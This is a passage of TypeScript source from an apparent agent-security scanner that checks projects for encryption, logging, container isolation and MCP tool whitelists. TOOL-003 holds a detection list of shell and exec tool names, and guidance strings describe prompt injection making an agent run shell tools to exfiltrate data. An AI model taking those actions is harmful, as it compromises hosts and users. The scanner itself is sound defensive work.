    } else if (dirReadSession004.state === 'read') {
      findings.push({
        checkId: 'SESSION-004',
        name: 'Secure Token Storage',
        description: 'Tokens should be stored securely',
        category: 'session-security',
        severity: 'medium',
        passed: hasSecureStorage,
        message: hasSecureStorage
          ? 'Secure token storage detected'
          : 'Consider using secure storage for sensitive tokens',
        fixable: false,
        guidance: 'Tokens stored in plaintext files or localStorage can be stolen by any process with file access or XSS attack, allowing full account takeover without credentials.',
      });
    }

    return findings;
  }

  /**
   * Data encryption checks
   */
  private async checkEncryption(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // ENCRYPT-001: Check for encryption at rest
    let hasEncryption = false;
    const dirReadEncrypt001 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadEncrypt001.state === 'read') {
      for (const file of dirReadEncrypt001.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('crypto') ||
              content.includes('encrypt') ||
              content.includes('aes-') ||
              content.includes('sodium')
            ) {
              hasEncryption = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadEncrypt001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENCRYPT-001', name: 'Encryption Implementation', description: 'Sensitive data should be encrypted at rest', category: 'encryption' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadEncrypt001.state === 'read') {
      findings.push({
        checkId: 'ENCRYPT-001',
        name: 'Encryption Implementation',
        description: 'Sensitive data should be encrypted at rest',
        category: 'encryption',
        severity: 'high',
        passed: hasEncryption,
        message: hasEncryption
          ? 'Encryption implementation detected'
          : 'Consider encrypting sensitive data at rest',
        fixable: false,
        guidance: 'Without encryption at rest, anyone with disk access (stolen laptop, compromised server, backup leak) can read sensitive data including credentials and user information.',
      });
    }

    // ENCRYPT-002: Check for secure hashing
    let hasSecureHashing = false;
    const dirReadEncrypt002 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadEncrypt002.state === 'read') {
      for (const file of dirReadEncrypt002.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('bcrypt') ||
              content.includes('argon2') ||
              content.includes('scrypt') ||
              content.includes('pbkdf2')
            ) {
              hasSecureHashing = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadEncrypt002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENCRYPT-002', name: 'Secure Password Hashing', description: 'Passwords should use secure hashing algorithms', category: 'encryption' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadEncrypt002.state === 'read') {
      findings.push({
        checkId: 'ENCRYPT-002',
        name: 'Secure Password Hashing',
        description: 'Passwords should use secure hashing algorithms',
        category: 'encryption',
        severity: 'critical',
        passed: hasSecureHashing,
        message: hasSecureHashing
          ? 'Secure hashing algorithm detected (bcrypt/argon2/scrypt)'
          : 'Use bcrypt, argon2, or scrypt for password hashing',
        fixable: false,
        guidance: 'Passwords hashed with fast algorithms (MD5, SHA1) can be cracked in bulk using rainbow tables or GPU brute-force. Bcrypt, argon2, and scrypt are deliberately slow to resist this.',
      });
    }

    // ENCRYPT-003: Check for weak algorithms
    let hasWeakAlgorithms = false;
    const dirReadEncrypt003 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadEncrypt003.state === 'read') {
      for (const file of dirReadEncrypt003.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('md5') ||
              content.includes('sha1') ||
              content.includes("'des'") ||
              content.includes('"des"')
            ) {
              hasWeakAlgorithms = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadEncrypt003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENCRYPT-003', name: 'Weak Cryptographic Algorithms', description: 'Avoid using weak cryptographic algorithms', category: 'encryption' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadEncrypt003.state === 'read') {
      findings.push({
        checkId: 'ENCRYPT-003',
        name: 'Weak Cryptographic Algorithms',
        description: 'Avoid using weak cryptographic algorithms',
        category: 'encryption',
        severity: 'high',
        passed: !hasWeakAlgorithms,
        message: hasWeakAlgorithms
          ? 'Weak algorithms detected (MD5/SHA1/DES) - use SHA-256+ and AES'
          : 'No weak cryptographic algorithms detected',
        fixable: false,
        guidance: 'MD5 and SHA1 have known collision attacks, and DES has a 56-bit key easily brute-forced with modern hardware. Data protected by these algorithms should be considered unprotected.',
      });
    }

    // ENCRYPT-004: Check for TLS configuration
    let hasTlsConfig = false;
    const dirReadEncrypt004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json'));
    if (dirReadEncrypt004.state === 'read') {
      for (const file of dirReadEncrypt004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('https') ||
              content.includes('tls') ||
              content.includes('ssl') ||
              content.includes('rejectUnauthorized')
            ) {
              hasTlsConfig = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadEncrypt004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENCRYPT-004', name: 'TLS Configuration', description: 'Communications should use TLS', category: 'encryption' }, 'source or config files (.ts, .js, .json)', 'No .ts or .js files in the scanned tree and no .json files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadEncrypt004.state === 'read') {
      findings.push({
        checkId: 'ENCRYPT-004',
        name: 'TLS Configuration',
        description: 'Communications should use TLS',
        category: 'encryption',
        severity: 'high',
        passed: hasTlsConfig,
        message: hasTlsConfig
          ? 'TLS/HTTPS configuration detected'
          : 'Ensure all communications use TLS',
        fixable: false,
        guidance: 'Without TLS, all network traffic including credentials, tokens, and sensitive data is transmitted in plaintext and can be intercepted by anyone on the network path.',
      });
    }

    return findings;
  }

  /**
   * Audit trail and logging security checks
   */
  private async checkAuditTrail(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // AUDIT-001: Check for audit logging
    let hasAuditLogging = false;
    const dirReadAudit001 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadAudit001.state === 'read') {
      for (const file of dirReadAudit001.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('audit') ||
              content.includes('winston') ||
              content.includes('pino') ||
              content.includes('bunyan')
            ) {
              hasAuditLogging = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadAudit001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUDIT-001', name: 'Audit Logging', description: 'Security-relevant events should be logged', category: 'audit' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadAudit001.state === 'read') {
      findings.push({
        checkId: 'AUDIT-001',
        name: 'Audit Logging',
        description: 'Security-relevant events should be logged',
        category: 'audit',
        severity: 'medium',
        passed: hasAuditLogging,
        message: hasAuditLogging
          ? 'Audit logging implementation detected'
          : 'Consider implementing audit logging for security events',
        fixable: false,
        guidance: 'Missing audit logs mean you cannot detect or investigate security incidents after they occur. Attackers operate undetected and forensic analysis becomes impossible.',
      });
    }

    // AUDIT-002: Check for log rotation
    let hasLogRotation = false;
    const dirReadAudit002 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json'));
    if (dirReadAudit002.state === 'read') {
      for (const file of dirReadAudit002.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('rotate') ||
              content.includes('maxFiles') ||
              content.includes('maxSize')
            ) {
              hasLogRotation = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadAudit002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUDIT-002', name: 'Log Rotation', description: 'Logs should have rotation configured', category: 'audit' }, 'source or config files (.ts, .js, .json)', 'No .ts or .js files in the scanned tree and no .json files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadAudit002.state === 'read') {
      findings.push({
        checkId: 'AUDIT-002',
        name: 'Log Rotation',
        description: 'Logs should have rotation configured',
        category: 'audit',
        severity: 'low',
        passed: hasLogRotation,
        message: hasLogRotation
          ? 'Log rotation configuration detected'
          : 'Consider configuring log rotation to manage disk space',
        fixable: false,
        guidance: 'Without log rotation, logs grow until they fill the disk, causing service outages. Attackers can also exploit this to trigger denial-of-service by generating excessive log entries.',
      });
    }

    // AUDIT-003: Check for error tracking
    let hasErrorTracking = false;
    const pkgReadAudit003 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadAudit003.state === 'read') {
      // Present-but-unparseable stays a measured fail (TOOL-001 precedent).
      try {
        const pkg = JSON.parse(pkgReadAudit003.content);
      const deps = { ...pkg.dependencies, ...pkg.devDependencies };
      hasErrorTracking = '@sentry/node' in deps || 'bugsnag' in deps || 'rollbar' in deps;
      } catch {}
    }

    if (pkgReadAudit003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUDIT-003', name: 'Error Tracking', description: 'Errors should be tracked for monitoring', category: 'audit' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadAudit003.state === 'read') {
      findings.push({
        checkId: 'AUDIT-003',
        name: 'Error Tracking',
        description: 'Errors should be tracked for monitoring',
        category: 'audit',
        severity: 'low',
        passed: hasErrorTracking,
        message: hasErrorTracking
          ? 'Error tracking service detected'
          : 'Consider using an error tracking service for production',
        fixable: false,
        guidance: 'Without error tracking, security-related failures (auth errors, injection attempts, rate limit hits) go unnoticed in production, giving attackers time to refine their approach.',
      });
    }

    // AUDIT-004: Check for no sensitive data in logs
    let hasLogSanitization = false;
    const dirReadAudit004 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadAudit004.state === 'read') {
      for (const file of dirReadAudit004.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            if (
              content.includes('redact') ||
              content.includes('mask') ||
              content.includes('sanitize')
            ) {
              hasLogSanitization = true;
              break;
            }
          } catch {}
        }
      }
    }

    if (dirReadAudit004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUDIT-004', name: 'Log Sanitization', description: 'Sensitive data should be redacted from logs', category: 'audit' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadAudit004.state === 'read') {
      findings.push({
        checkId: 'AUDIT-004',
        name: 'Log Sanitization',
        description: 'Sensitive data should be redacted from logs',
        category: 'audit',
        severity: 'high',
        passed: hasLogSanitization,
        message: hasLogSanitization
          ? 'Log sanitization patterns detected'
          : 'Consider redacting sensitive data (passwords, tokens) from logs',
        fixable: false,
        guidance: 'Unsanitized logs containing passwords, tokens, or PII become a secondary breach vector. Log aggregation services, backups, and support teams all gain access to sensitive data.',
      });
    }

    return findings;
  }

  /**
   * Process isolation and sandboxing checks
   */
  private async checkSandboxing(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // SANDBOX-001: Check for Docker/container usage.
    // #458 — containerization is a mitigation this check RECOMMENDS, so its
    // absence is the finding, never a not-applicable record: the fail keeps
    // `passed: false` and gains `file` naming the path the fix creates
    // (GIT-001's advisory shape), which keeps it off the pathless noise floor.
    // The probes go through `readCheckSubject` rather than `fs.access` because
    // tracked-fs does not ledger a failed `access` — a probe obstructed by
    // EACCES must reach the unreadable-inputs channel, not vanish. SANDBOX-
    // 002/003/004 reuse these probes, so `filesRead` does not inflate. Other
    // coverage counts do move: probes that were `access` calls are now
    // content reads, so this category's `pathsInspected` shrinks and its
    // examined/unevidenced accounting shifts accordingly (measured).
    const containerProbes = [
      await readCheckSubject(path.join(targetDir, 'Dockerfile')),
      await readCheckSubject(path.join(targetDir, 'docker-compose.yml')),
      await readCheckSubject(path.join(targetDir, 'docker-compose.yaml')),
    ];
    const hasContainerization = containerProbes.some((p) => p.state === 'read');
    if (hasContainerization || containerProbes.every((p) => p.state === 'absent')) {
      const sandbox001: SecurityFindingDraft = {
        checkId: 'SANDBOX-001',
        name: 'Container Isolation',
        description: 'Applications should run in isolated containers',
        category: 'sandboxing',
        severity: 'medium',
        passed: hasContainerization,
        message: hasContainerization
          ? 'Container configuration detected'
          : 'Consider running in Docker containers for isolation',
        fixable: false,
        guidance: 'Without container isolation, a compromised application has direct access to the host filesystem, network, and other processes. Containers limit the blast radius of a breach.',
      };
      if (!hasContainerization) {
        // Absent-mitigation advisory: `file` is the path the fix creates.
        sandbox001.file = 'Dockerfile';
      }
      findings.push(sandbox001);
    }
    // else: no probe read and at least one failed for a reason other than
    // absence — containerization is UNKNOWN, not absent. Emit nothing; the
    // ledger's unreadable-inputs channel discloses the obstruction (#458).

    // SANDBOX-002: Check for non-root execution.
    // #458 — this boolean was the class's root defect: it collapsed "no
    // Dockerfile" with "runs as root". Absent Dockerfile => not-applicable
    // (there is no container execution to measure — SANDBOX-001 carries the
    // containerization advisory); unread => no record; read => measured.
    // Reuses SANDBOX-001's Dockerfile read so one scan pass cannot classify
    // the same subject two different ways.
    const dockerfileRead = containerProbes[0];
    if (dockerfileRead.state === 'absent') {
      findings.push({
        checkId: 'SANDBOX-002',
        name: 'Non-Root Execution',
        description: 'Containers should not run as root',
        category: 'sandboxing',
        notApplicable: {
          subject: 'Dockerfile',
          reason: 'No Dockerfile in the scanned tree, so there is no container execution to measure for root privilege. SANDBOX-001 carries the containerization advisory.',
        },
        message: 'Not applicable: no Dockerfile to measure for root execution',
        fixable: false,
      });
    } else if (dockerfileRead.state === 'read') {
      const hasNonRootConfig =
        dockerfileRead.content.includes('USER ') && !dockerfileRead.content.includes('USER root');
      findings.push({
        checkId: 'SANDBOX-002',
        name: 'Non-Root Execution',
        description: 'Containers should not run as root',
        category: 'sandboxing',
        severity: 'high',
        passed: hasNonRootConfig,
        message: hasNonRootConfig
          ? 'Non-root user configured in Dockerfile'
          : 'Configure containers to run as non-root user',
        fixable: false,
        guidance: 'Containers running as root can escape container isolation more easily. A container breakout as root grants full control of the host system.',
      });
    }

    // SANDBOX-003: Check for resource limits
    // #458 — reuses SANDBOX-001's compose probes so one scan pass cannot
    // classify the same subject two different ways (and does not read it
    // twice). A readable .yaml decides, else a readable .yml (the original
    // precedence, verdict unchanged). Both absent => not-applicable; neither
    // read and either obstructed => nothing.
    const composeYmlRead = containerProbes[1];
    const composeYamlRead = containerProbes[2];
    const composeRead: SubjectRead =
      composeYamlRead.state === 'read' ? composeYamlRead
      : composeYmlRead.state === 'read' ? composeYmlRead
      : composeYmlRead.state === 'unread' || composeYamlRead.state === 'unread' ? { state: 'unread' }
      : { state: 'absent' };
    let hasResourceLimits = false;
    if (composeRead.state === 'read') {
      const content = composeRead.content;
      hasResourceLimits = content.includes('mem_limit') || content.includes('cpus') || content.includes('deploy:');
    }

    if (composeRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SANDBOX-003', name: 'Resource Limits', description: 'Containers should have resource limits', category: 'sandboxing' }, 'docker-compose.yml', 'No docker-compose.yml or docker-compose.yaml in the scanned tree, so there is no container configuration to inspect.'));
    } else if (composeRead.state === 'read') {
      findings.push({
        checkId: 'SANDBOX-003',
        name: 'Resource Limits',
        description: 'Containers should have resource limits',
        category: 'sandboxing',
        severity: 'medium',
        passed: hasResourceLimits,
        message: hasResourceLimits
          ? 'Resource limits configured'
          : 'Consider setting CPU and memory limits for containers',
        fixable: false,
        guidance: 'Without resource limits, a single compromised or buggy container can consume all host CPU and memory, causing denial-of-service for every other service on the machine.',
      });
    }

    // SANDBOX-004: Check for read-only filesystem
    // #458 — reuses SANDBOX-003's docker-compose.yml read; this check has
    // only ever read the .yml spelling, and that stays as it is.
    let hasReadOnlyFs = false;
    if (composeYmlRead.state === 'read') {
      hasReadOnlyFs = composeYmlRead.content.includes('read_only: true');
    }

    if (composeYmlRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'SANDBOX-004', name: 'Read-Only Filesystem', description: 'Containers should use read-only filesystem where possible', category: 'sandboxing' }, 'docker-compose.yml', 'No docker-compose.yml in the scanned tree, so there is no container configuration to inspect.'));
    } else if (composeYmlRead.state === 'read') {
      findings.push({
        checkId: 'SANDBOX-004',
        name: 'Read-Only Filesystem',
        description: 'Containers should use read-only filesystem where possible',
        category: 'sandboxing',
        severity: 'low',
        passed: hasReadOnlyFs,
        message: hasReadOnlyFs
          ? 'Read-only filesystem configured'
          : 'Consider using read-only filesystem for containers',
        fixable: false,
        guidance: 'A writable filesystem allows attackers to drop malware, modify binaries, or plant persistence mechanisms inside the container. Read-only filesystems prevent post-exploitation tampering.',
      });
    }

    return findings;
  }

  /**
   * MCP tool permission boundary checks
   */
  private async checkToolBoundaries(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // #458 — one errno-classified read shared by TOOL-001/002/003: absent
    // config => not-applicable naming the subject, unread => nothing (the
    // ledger's unreadable-inputs channel carries the obstruction), read =>
    // their verdict; present-but-unparseable JSON keeps today's fail: a
    // config that exists and cannot be parsed is a measured defect of the
    // subject, not a missing subject. #637: the subject is the SET of root
    // spellings (`ROOT_MCP_CONFIG_FILES`); every spelling that exists is
    // evaluated on its own and each record names its file.
    const rootMcp = await readRootMcpConfigs(targetDir);

    if (rootMcp.state === 'absent') {
      const reason = `No ${ROOT_MCP_CONFIG_SUBJECT} in the scanned tree, so there are no tool boundaries to measure.`;
      findings.push({
        checkId: 'TOOL-001',
        name: 'Tool Whitelisting',
        description: 'MCP servers should have explicit tool whitelists',
        category: 'tool-boundaries',
        notApplicable: {
          subject: ROOT_MCP_CONFIG_SUBJECT,
          reason,
        },
        message: `Not applicable: no ${ROOT_MCP_CONFIG_SUBJECT} to measure for tool whitelisting`,
        fixable: false,
      });
      findings.push(notApplicableRecord({ checkId: 'TOOL-002', name: 'Tool Resource Constraints', description: 'MCP tools should have resource constraints', category: 'tool-boundaries' }, ROOT_MCP_CONFIG_SUBJECT, reason));
      findings.push(notApplicableRecord({ checkId: 'TOOL-003', name: 'Dangerous Tool Detection', description: 'Identify potentially dangerous MCP tools', category: 'tool-boundaries' }, ROOT_MCP_CONFIG_SUBJECT, reason));
    }

    for (const cfg of rootMcp.configs) {
      let mcpConfig: Record<string, unknown> | null = null;
      try {
        mcpConfig = JSON.parse(cfg.content);
      } catch {}

      // TOOL-001: Check for tool whitelisting. It passes only when the config
      // has at least one server and EVERY server declares a whitelist (#669):
      // one listed server used to pass the file for all of them, and a
      // wildcard `["*"]` counted as a whitelist.
      const tool001Servers = mcpServerEntries(mcpConfig).filter(([, server]) => server && typeof server === 'object');
      const unlistedServers = tool001Servers
        .filter(([, server]) => !serverHasToolWhitelist(server as { allowedTools?: unknown }))
        .map(([name]) => name);
      const hasToolWhitelist = tool001Servers.length > 0 && unlistedServers.length === 0;
      const unlistedShown = unlistedServers.slice(0, 5).map(serverNameForMessage).join(', ');
      const unlistedMore = unlistedServers.length > 5 ? ` and ${unlistedServers.length - 5} more` : '';
      findings.push({
        checkId: 'TOOL-001',
        name: 'Tool Whitelisting',
        description: 'MCP servers should have explicit tool whitelists',
        category: 'tool-boundaries',
        severity: 'high',
        passed: hasToolWhitelist,
        message: hasToolWhitelist
          ? 'Tool whitelisting configured'
          : unlistedServers.length > 0
            ? `Configure allowedTools on ${unlistedShown}${unlistedMore}: each server needs a list of tool names with no "*" entry`
            : 'Configure allowedTools to restrict MCP server capabilities',
        file: cfg.name,
        fixable: false,
        guidance: 'Without an explicit tool whitelist, MCP servers expose all available tools to the AI agent. A prompt injection attack can invoke any tool, including destructive ones.',
      });

      // TOOL-002: Check for resource constraints
      let hasResourceConstraints = false;
      for (const [, entry] of mcpServerEntries(mcpConfig)) {
        if (!entry || typeof entry !== 'object') continue;
        const server = entry as { maxTokens?: number; timeout?: number };
        if (server.maxTokens || server.timeout) {
          hasResourceConstraints = true;
          break;
        }
      }
      findings.push({
        checkId: 'TOOL-002',
        name: 'Tool Resource Constraints',
        description: 'MCP tools should have resource constraints',
        category: 'tool-boundaries',
        severity: 'medium',
        passed: hasResourceConstraints,
        message: hasResourceConstraints
          ? 'Resource constraints configured'
          : 'Consider setting maxTokens and timeout for MCP tools',
        file: cfg.name,
        fixable: false,
        guidance: 'Without token limits and timeouts, a runaway or malicious tool call can consume unlimited API credits and block the agent indefinitely.',
      });

      // TOOL-003: Check for dangerous tool usage, matched as whole words of
      // the server name (#669): `execute-shell` matches, `filesystem` does not.
      let hasDangerousTools = false;
      const dangerousTools = ['shell', 'exec', 'system', 'eval', 'run_command'];
      for (const [name] of mcpServerEntries(mcpConfig)) {
        if (dangerousTools.some((dangerous) => serverNameHasTerm(name, dangerous))) {
          hasDangerousTools = true;
          break;
        }
      }
      findings.push({
        checkId: 'TOOL-003',
        name: 'Dangerous Tool Detection',
        description: 'Identify potentially dangerous MCP tools',
        category: 'tool-boundaries',
        severity: 'high',
        passed: !hasDangerousTools,
        message: hasDangerousTools
          ? 'Potentially dangerous tools detected (shell/exec) - ensure proper restrictions'
          : 'No obvious dangerous tools detected',
        file: cfg.name,
        fixable: false,
        guidance: 'Shell and exec tools give the AI agent arbitrary command execution on the host. A prompt injection can leverage these to exfiltrate data, install malware, or pivot to other systems.',
      });
    }

    // TOOL-004: Check for tool confirmation requirements
    let hasConfirmation = false;
    const claudeReadTool004 = await readCheckSubject(path.join(targetDir, 'CLAUDE.md'));
    if (claudeReadTool004.state === 'read') {
      const content = claudeReadTool004.content;
      hasConfirmation =
        content.toLowerCase().includes('confirm') ||
        content.toLowerCase().includes('approval') ||
        content.toLowerCase().includes('ask before');
    }

    if (claudeReadTool004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'TOOL-004', name: 'Tool Confirmation Requirements', description: 'Dangerous operations should require confirmation', category: 'tool-boundaries' }, 'CLAUDE.md', 'No CLAUDE.md in the scanned tree, so there is no system prompt file to inspect.'));
    } else if (claudeReadTool004.state === 'read') {
      findings.push({
        checkId: 'TOOL-004',
        name: 'Tool Confirmation Requirements',
        description: 'Dangerous operations should require confirmation',
        category: 'tool-boundaries',
        severity: 'medium',
        passed: hasConfirmation,
        message: hasConfirmation
          ? 'Tool confirmation instructions detected'
          : 'Consider requiring confirmation for destructive operations',
        fixable: false,
        guidance: 'Without confirmation gates, the AI agent can execute destructive operations (file deletion, database drops, deployments) in a single step with no human checkpoint.',
      });
    }

    return findings;
  }

  calculateScore(findings: SecurityFindingDraft[]): {
    score: number;
    maxScore: number;
  } {
    return calculateSecurityScore(findings);
  }

  /**
   * Settle a result's score from a findings set: recompute the composite and
   * re-apply the #259 verdict-band clamp in one step.
   *
   * The CLI recalculates the score at eight points after `scan()` returns
   * (post-NanoMind merge, post-infrastructure merge, post-.hmaignore
   * re-filter, per command). Every one of those must go through here — a
   * bare `calculateScore()` assignment silently drops the clamp and leaves
   * `scoreClamped` describing a score that no longer exists. Pass the same
   * findings array the verdict is built from, so the number and the verdict
   * can never be computed off different evidence.
   */
  applyScore(
    result: {
      score: number;
      rawScore?: number;
      scoreClamped?: boolean;
    },
    findings: SecurityFindingDraft[],
  ): void {
    const { score: rawScore } = this.calculateScore(findings);
    const { score, clamped } = clampScoreToVerdictBand(rawScore, findings);
    result.score = score;
    result.rawScore = rawScore;
    result.scoreClamped = clamped;
  }

  // The `--fix` backup store and `rollback` are in `./backup-store`. These are
  // the entry points the scan, the fix writes, the CLI and harden-soul call.

  /** The gate in front of every fix write. See `BackupStore.ensureBackupCovers`. */
  private ensureBackupCovers(filePath: string): Promise<boolean> {
    return this.backups.ensureBackupCovers(filePath);
  }

  /** The gate in front of every `chmod` a fix makes. See `BackupStore.ensureModeRecorded`. */
  private ensureModeRecorded(filePath: string): Promise<boolean> {
    return this.backups.ensureModeRecorded(filePath);
  }

  /** Whether a path a fix would write is inside the backup this run created. See `BackupStore.isInsideOwnBackup`. */
  private isInsideOwnBackup(absPath: string): Promise<'yes' | 'no' | 'unknown'> {
    return this.backups.isInsideOwnBackup(absPath);
  }

  /** Whether a directory a walk reaches is the backup this run created. See `BackupStore.isOwnBackupDir`. */
  private isOwnBackupDir(dirPath: string): Promise<boolean> {
    return this.backups.isOwnBackupDir(dirPath);
  }

  /** Create this run's backup directory and its manifest, before any fix runs. See `BackupStore.createBackup`. */
  private createBackup(targetDir: string): Promise<string> {
    return this.backups.createBackup(targetDir);
  }

  /** A new run directory under `baseReal`, proven new. See `BackupStore.createRunBackupDir`. */
  private createRunBackupDir(baseReal: string): Promise<string> {
    return this.backups.createRunBackupDir(baseReal);
  }

  /**
   * Take a backup for a mutation that happens outside `scan()`. Returns the
   * backup directory, or null when no backup could be taken, and a null must
   * abandon the write. See `BackupStore.beginExternalBackup`.
   */
  beginExternalBackup(targetDir: string): Promise<string | null> {
    return this.backups.beginExternalBackup(targetDir);
  }

  /**
   * Remove the run `beginExternalBackup` created when it holds nothing to
   * undo. See `BackupStore.discardExternalBackupIfEmpty`.
   */
  discardExternalBackupIfEmpty(): Promise<boolean> {
    return this.backups.discardExternalBackupIfEmpty();
  }

  /** Candidates the last backup withheld because they resolve outside the scanned tree. */
  backupWithheldLinks(): WithheldLink[] {
    return this.backups.backupWithheldLinks();
  }

  /**
   * The guard `secure --fix` hands to `hardenSoul`: false when no recoverable
   * copy could be made. See `BackupStore.ensureGovernanceBackup`.
   */
  ensureGovernanceBackup(targetDir: string, relPath: string): Promise<boolean> {
    return this.backups.ensureGovernanceBackup(targetDir, relPath);
  }

  /**
   * Record what a fix stage created, with content hashes, so rollback can
   * remove generated files without guessing. See `BackupStore.recordCreatedFiles`.
   */
  recordCreatedFiles(
    targetDir: string,
    backupPath: string | undefined,
    candidatePaths: readonly string[],
  ): Promise<void> {
    return this.backups.recordCreatedFiles(targetDir, backupPath, candidatePaths);
  }

  /**
   * Rollback to the most recent backup, and return what it actually did. See
   * `BackupStore.rollback`.
   */
  rollback(targetDir: string, opts: RollbackOptions = {}): Promise<RollbackReport> {
    return this.backups.rollback(targetDir, opts);
  }

  /**
   * Resolve a relative path to a real location inside the tree, or say why it
   * does not stay there. See `./contain` for the whole argument.
   *
   * Delegates rather than implements: the fix-write side needs this exact
   * property (#270) and `SoulScanner.hardenSoul` needs it too, and a second
   * copy of "is this path inside the tree" is what let the write side and the
   * restore side disagree for four rounds.
   */
  private async resolveInsideTree(
    targetReal: string,
    rel: string,
    opts: { followLeafLink: boolean },
  ): Promise<ResolveOutcome> {
    return containResolveInsideTree(targetReal, rel, opts);
  }

  /**
   * Recursively find SKILL.md and *.skill.md files
   * Skips node_modules and limits depth to 5
   */
  private async findSkillFiles(dir: string, depth: number = 0, rootDir?: string): Promise<string[]> {
    if (depth > 5) {
      return [];
    }

    // Single-FILE target: the readdir() below throws on a file path and
    // silently returns nothing, so `secure SKILL.md` skipped every SKILL-*
    // check and reported a false-clean verdict on a malicious lone skill
    // (e.g. a reverse-shell SKILL.md scored ~98/100 "Usable"; audit 2026-06-01).
    // When the caller points us straight at a skill file, scan it.
    if (depth === 0 && !rootDir) {
      try {
        const st = await fs.stat(dir);
        if (st.isFile()) {
          const base = path.basename(dir);
          return base === 'SKILL.md' || base.endsWith('.skill.md') ? [dir] : [];
        }
      } catch {
        return [];
      }
    }

    const baseDir = rootDir || dir;
    const skillFiles: string[] = [];

    try {
      const entries = await fs.readdir(dir, { withFileTypes: true });

      for (const entry of entries) {
        // Skip symlinks to prevent path traversal
        if (entry.isSymbolicLink()) {
          continue;
        }

        const fullPath = path.join(dir, entry.name);

        // Validate path is within directory (no path traversal)
        if (!this.isPathWithinDirectory(fullPath, baseDir)) {
          continue;
        }

        if (entry.isDirectory()) {
          // Skip node_modules and hidden directories, except the dot-directories
          // skills are actually kept in (`SKILL_WALK_DOT_DIRS`, `.claude` among them).
          if (entry.name === 'node_modules') continue;
          if (entry.name.startsWith('.') && !SKILL_WALK_DOT_DIRS.has(entry.name)) {
            continue;
          }

          const subFiles = await this.findSkillFiles(fullPath, depth + 1, baseDir);
          skillFiles.push(...subFiles);
        } else if (entry.isFile()) {
          // Match SKILL.md or *.skill.md
          if (entry.name === 'SKILL.md' || entry.name.endsWith('.skill.md')) {
            skillFiles.push(fullPath);
          }
        }
      }
    } catch {
      // Directory not accessible, skip
    }

    return skillFiles;
  }

  /**
   * OpenClaw skill security checks (SKILL-001 to SKILL-024)
   */
  private async checkOpenclawSkills(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    // 1-based line of the first vendor-shaped key or JWT in a skill body, or
    // undefined. Lines that carry the skill's own signature or guard hash are
